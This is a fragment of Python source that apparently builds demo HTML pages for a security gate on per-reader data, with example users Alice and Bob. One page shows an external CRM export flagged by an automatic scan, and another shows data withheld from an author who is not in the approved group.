        "the <b>security check</b> for per-reader data. The page's button would put each reader's own "
        "deals into a link to another site, so the automatic scan flags this version and no reader "
        "gets data, not even an Admin, until an Admin approves it anyway.",
        "Bob (Sales, Reader) sees the held note; you see the finding on the artifact page, under Data.",
    ),
    _GATE_BODY + '<p><button id="send-crm" type="button">Send my deals to the CRM</button></p>\n',
    _GATE_PANELS,
    extra_js=_CRM_EXPORT_JS,
)

UNAPPROVED_HTML = _page(
    "Finance view of the sales pipeline",
    "Alice's page for the sales team: each rep sees their own latest deals.",
    note_box(
        "an author <b>not approved for per-reader data</b>. Alice published this version, and she is "
        "not in the Artifact live-data authors group, so readers get no data until an Admin adds "
        "her. The code itself was approved by an Admin (this stack has no model for the automatic check).",
        "Bob (Sales, Reader) before and after an Admin adds Alice to the group; you on the artifact page.",
    ),
    _GATE_BODY,
    _GATE_PANELS,
)
